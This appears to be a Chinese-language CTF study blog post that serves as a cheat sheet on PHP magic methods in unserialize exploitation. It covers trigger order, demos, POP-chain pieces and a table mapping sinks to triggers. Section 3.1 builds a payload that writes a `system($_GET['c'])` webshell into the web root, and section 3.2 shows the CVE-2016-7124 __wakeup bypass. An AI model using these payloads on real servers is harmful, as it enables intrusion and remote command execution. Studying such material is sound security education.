---
title: "PHP 反序列化 16 个魔术方法速查：触发顺序、三个扳机和串接件"
date: 2026-12-06 18:40:00 +0800
categories: [工具速查]
tags: [PHP, 反序列化, 魔术方法, POP链, 知识点]
---

魔术方法是以 `__` 开头、由 PHP 在特定时机自动调用的方法。反序列化题里它们就是扳机——payload 里把属性值塞好，PHP 自己帮你把代码跑起来。

这份是给自己攒的速查，按"序列化侧 / 反序列化侧 / 用不上"重新排过，做题时从危险操作反查谁能触发它。

## 一、16 个魔术方法总表

| 方法 | 触发时机 | 参数 | 返回值 | 反序列化里的分量 |
| --- | --- | --- | --- | --- |
| `__construct()` | `new` 创建对象时 | 自定义 | 无（返回的是新对象本身） | ❌ `unserialize` 不触发 |
| `__destruct()` | 对象销毁 / 脚本结束时 | 无 | 无 | ⭐⭐⭐ 最稳的扳机 |
| `__call($n, $a)` | 调不可访问 / 不存在的实例方法 | 方法名、参数数组 | 任意 | ⭐⭐ 串接链 |
| `__callStatic($n, $a)` | 静态方式调不可访问 / 不存在的方法 | 同上 | 任意 | ⭐ 少见 |
| `__get($name)` | 读不可访问 / 不存在的属性 | 属性名 | 任意 | ⭐⭐ 串接链 |
| `__set($name, $value)` | 写不可访问 / 不存在的属性 | 属性名、值 | 无 | ⭐⭐ 串接链 |
| `__isset($name)` | 对不可访问属性用 `isset()` / `empty()` | 属性名 | bool | ⭐ 辅助 |
| `__unset($name)` | 对不可访问属性用 `unset()` | 属性名 | 无 | ⭐ 辅助 |
| `__sleep()` | `serialize()` 之前 | 无 | 必须返回属性名数组 | ⭐ 构造 payload 时偶尔用 |
| `__wakeup()` | `unserialize()` 属性填好之后 | 无 | 无 | ⭐⭐⭐ 第一道扳机 |
| `__toString()` | 对象被当字符串用（`echo`、拼接、`strtolower`） | 无 | 必须返回字符串 | ⭐⭐⭐ 极易撞上 |
| `__invoke()` | 对象被当函数调用 `$obj()` | 自定义 | 自定义 | ⭐⭐⭐ 常是链条终点 |
| `__set_state($arr)` | `var_export()` 导出的代码被执行时 | 属性数组 | 对象 | ❌ 与 unserialize 无关 |
| `__clone()` | `clone` 复制完成时 | 无 | 无 | ❌ 无关 |
| `__autoload($class)` | `new` 一个未定义类时 | 类名 | 无 | ❌ PHP 8 已移除 |
| `__debugInfo()` | `var_dump()` 打印对象时 | 无 | 数组 | ❌ 无关 |

PHP 7.4 起多了两个新接口，会取代 `__sleep` / `__wakeup`：

| 方法 | 触发时机 | 说明 |
| --- | --- | --- |
| `__serialize()` | `serialize()` 时 | 返回一个数组，替代 `__sleep` |
| `__unserialize($data)` | `unserialize()` 时 | 接收那个数组，替代 `__wakeup` |

两个同时存在时，新接口优先。

## 二、触发顺序（先背这个）

serialize 走哪条路：

```text
serialize($obj)
  ├─ 定义了 __serialize()  → 调它，拿返回的数组打包（跳过 __sleep）
  ├─ 否则定义了 __sleep()  → 调它，按返回的属性名列表打包
  └─ 都没定义            → 全部属性打包
```

unserialize 走哪条路：

```text
unserialize($str)
  ├─ ① 先按字符串把对象和属性填好   ← 这一步不碰任何魔术方法
  ├─ ② 定义了 __unserialize() → 调它（PHP 7.4+，优先）
  ├─ ③ 否则定义了 __wakeup()  → 调它
  └─ ④ 对象正常使用 → 脚本结束 / 被 unset → __destruct()
```

关键：第 ① 步是"直接写属性表"，所以 `__construct` 不跑，`__set` 也不跑。

一个 demo 看清楚：

```php
<?php
class Demo {
    public $name = 'x';
    public function __construct() { echo "1 __construct\n"; }
    public function __wakeup()    { echo "2 __wakeup\n"; }
    public function __destruct()  { echo "3 __destruct\n"; }
}

echo "-- new --\n";
$d = new Demo();

echo "-- serialize --\n";
$s = serialize($d);
echo $s, "\n";

echo "-- unserialize --\n";
$o = unserialize($s);

echo "-- end --\n";
```

输出：

```text
-- new --
1 __construct
-- serialize --
O:4:"Demo":1:{s:4:"name";s:1:"x";}
-- unserialize --
2 __wakeup
-- end --
3 __destruct
```

`__construct` 只出现一次，是 `new` 那次的。反序列化走的是 `__wakeup` → `__destruct`。这就是后面打利用链的底层机制。

## 三、三个真正的扳机（⭐⭐⭐）

### 3.1 `__destruct()`

触发：对象被 `unset`、引用计数归零、或者脚本结束。脚本结束必跑，攻击者不用等任何条件，所以最稳。

典型的危险写法：

```php
class FileWriter {
    public $filename;
    public $content;
    public function __destruct() {
        file_put_contents($this->filename, $this->content);   // 可控路径 + 可控内容
    }
}
```

构造 payload 的套路（本地跑一遍，让 PHP 帮你算长度）：

```php
$obj = new FileWriter();
$obj->filename = "/var/www/html/shell.php";
$obj->content  = "<?php system(\$_GET['c']); ?>";
echo serialize($obj);
```

销毁顺序是后创建的先销毁（栈式 LIFO），写多对象链的时候会影响 `__destruct` 的先后。

### 3.2 `__wakeup()`

触发：`unserialize()` 把属性填好之后。危险写法一般是 `include $this->file;`、`$this->connect()`、`eval($this->code)` 这类。

绕过：CVE-2016-7124，把属性数量写大，PHP 认为数据不完整就跳过 `__wakeup`。

```php
// 真实只有 1 个属性 name，这里声明 2 个
O:4:"Demo":2:{s:4:"name";s:3:"abc";}
```

影响 PHP 5.6.25 之前、7.0.10 之前。新版 PHP 已修复，别在 8.x 上试。

### 3.3 `__unserialize($data)`

PHP 7.4+ 的新接口。和 `__wakeup` 同时定义时它优先，所以 CVE-2016-7124 那种"属性数写大"的绕过对它无效。

## 四、串接件（⭐⭐）

### 4.1 属性四兄弟：`__get` / `__set` / `__isset` / `__unset`

| 场景（类外部） | `__get` | `__set` | `__isset` | `__unset` |
| --- | --- | --- | --- | --- |
| 操作 `public` 属性 | ❌ | ❌ | ❌ | ❌ |
| 操作 `private` / `protected` 属性 | ✅ | ✅ | ✅ | ✅ |
| 操作不存在的属性 | ✅ | ✅ | ✅ | ✅ |
| 类内部 `$this->x` | ❌ | ❌ | ❌ | ❌ |

一句话：`public` 能直接干，轮不到魔术方法；只有"够不着"的时候才叫它们出来救火。

一个 demo 把四个全跑一遍：

```php
<?php
class Model {
    private $data = [];
    public function __get($k)    { echo "__get($k)\n";    return $this->data[$k] ?? null; }
    public function __set($k, $v) { echo "__set($k,$v)\n"; $this->data[$k] = $v; }
    public function __isset($k)  { echo "__isset($k)\n";  return isset($this->data[$k]); }
    public function __unset($k)  { echo "__unset($k)\n";  unset($this->data[$k]); }
}

$m = new Model();
$m->age = 18;             // __set(age,18)
echo $m->age, "\n";       // __get(age) → 18
var_dump(isset($m->age)); // __isset(age) → true
unset($m->age);           // __unset(age)
var_dump(isset($m->age)); // __isset(age) → false
```

CTF 意义：反序列化给私有属性赋值不触发 `__set`（序列化数据直接写进属性表）。`__set` 只在对象内部代码执行赋值语句时才触发，所以它在 POP 链里通常是"中间站"——被 `__destruct` / `__wakeup` 里的赋值语句带出来。

### 4.2 方法调用：`__call` / `__callStatic`

| 场景 | `__call` | `__callStatic` |
| --- | --- | --- |
| 调 `public` 方法 | ❌ | ❌ |
| `$obj->f()`，f 是 private / protected / 不存在 | ✅ | ❌ |
| `Class::f()`，f 不可访问 / 不存在 | ❌ | ✅ |

```php
<?php
class A {
    public function __call($n, $a)               { echo "实例 __call: $n(" . implode(',', $a) . ")\n"; }
    public static function __callStatic($n, $a)  { echo "静态 __callStatic: $n(" . implode(',', $a) . ")\n"; }
}

$a = new A();
$a->run('x');    // 实例 __call: run(x)
A::run('y');     // 静态 __callStatic: run(y)
```

`$arguments` 永远是数组，哪怕只传了一个参数。`__callStatic` 必须声明成 `public static`。

### 4.3 `__toString` / `__invoke`

```php
<?php
class T {
    public function __toString()  { echo "→ __toString\n"; return 'str'; }
    public function __invoke($x)  { echo "→ __invoke($x)\n"; }
}

$t = new T();
echo $t;              // __toString
$s = "hi " . $t;      // __toString
echo strtolower($t);  // __toString（很多题就是这里撞上的）
$t('cmd');            // __invoke
```

`__toString` 的触发点比想象中多：`echo`、字符串拼接、`strtolower`、`preg_match` 的参数、`in_array` 比较、`file_exists($obj)` 都可能。`__invoke` 常是链条终点，比如 `$this->func($arg)` 里 func 可控时，换成一个有 `__invoke` 的类。

## 五、序列化侧（⭐）

```php
<?php
class U {
    public $name  = 'admin';
    public $token = 'secret';
    public function __sleep() { return ['name']; }   // 只序列化 name
}

echo serialize(new U());   // O:1:"U":1:{s:4:"name";s:5:"admin";}
```

`__sleep` 必须返回数组，元素是属性名；返回空或者不返回会报 `E_NOTICE` 并序列化成 `NULL`。它的正当用途是过滤敏感字段（密码、session key 不进 session 文件）。

## 六、反序列化用不上的四个（了解即可）

- `__set_state(array $props)`：`var_export()` 导出的 `U::__set_state([...])` 被执行时调用，必须 `static`。跟 `unserialize` 无关，别混。
- `__clone()`：`clone` 完成后调用，PHP 默认是浅复制，引用属性还指向原来那个对象。
- `__autoload($class)`：`new` 一个未定义类时调用。PHP 7.2 废弃、8.0 移除，现在一律用 `spl_autoload_register`。
- `__debugInfo()`：`var_dump()` 时调用，返回数组替换默认输出。PHP 5.6+。

## 七、做题时怎么用

从"危险操作"反查"谁能触发它"：

| 源码里看到什么 | 谁可能触发它 |
| --- | --- |
| `system` / `exec` / `eval` 写在 `__destruct` 里 | 任何反序列化点，最稳 |
| `include $this->file` 写在 `__wakeup` 里 | 直接给 file 赋值就行 |
| `$this->obj->method()`，obj 可控 | 把 obj 换成别的类 → 走 `__call` |
| `echo $this->x` / `strtolower($this->x)` | x 可控 → 换成有 `__toString` 的类 |
| `$this->func($arg)`，func 可控 | 换成有 `__invoke` 的类 |
| `file_put_contents($this->f, $this->c)` | 直接写 shell |

套路就一句：从 `__wakeup` / `__destruct` 出发，看哪个属性的值能顺路触发下一个魔术方法，一路摸到执行危险函数那一环。

![七个高频方法的触发时机对照](https://toxic1-sudo.github.io/assets/posts/php-magic-methods/trigger-timing.png)
